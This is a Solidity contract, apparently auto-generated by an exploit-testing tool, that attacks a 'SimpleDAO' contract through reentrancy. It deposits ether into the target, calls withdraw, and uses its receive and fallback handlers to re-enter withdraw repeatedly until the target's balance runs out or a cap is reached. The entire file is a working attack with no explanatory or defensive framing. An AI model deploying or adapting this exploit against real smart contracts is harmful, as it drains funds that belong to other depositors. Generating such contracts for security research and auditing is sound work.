// SPDX-License-Identifier: MIT
// Auto-generated Attacker for SimpleDAO
// Pattern: standard
pragma solidity ^0.8.20;

interface ISimpleDAO {
    function donate(address to) external payable;
    function withdraw(uint256 amount) external;
    function credit(address) external view returns (uint256);
}

contract SimpleDAO_Attacker {
    ISimpleDAO public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = ISimpleDAO(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.donate{value: amount}(address(this));
    }

    function triggerAttack() external {
        target.withdraw(attackAmount);
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.donate{value: msg.value}(address(this));
        target.withdraw(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdraw(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.withdraw(attackAmount);
        }
    }
}
